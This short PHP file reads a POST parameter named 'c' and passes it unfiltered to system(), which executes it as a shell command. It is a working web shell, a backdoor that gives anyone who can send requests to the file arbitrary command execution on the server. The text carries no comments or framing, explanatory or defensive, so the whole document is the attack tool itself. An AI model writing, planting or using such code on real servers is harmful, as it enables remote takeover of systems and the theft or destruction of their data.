<?php
function run() {
    global $cmd;
    system($cmd);
}
$cmd = $_POST['c'];
run();
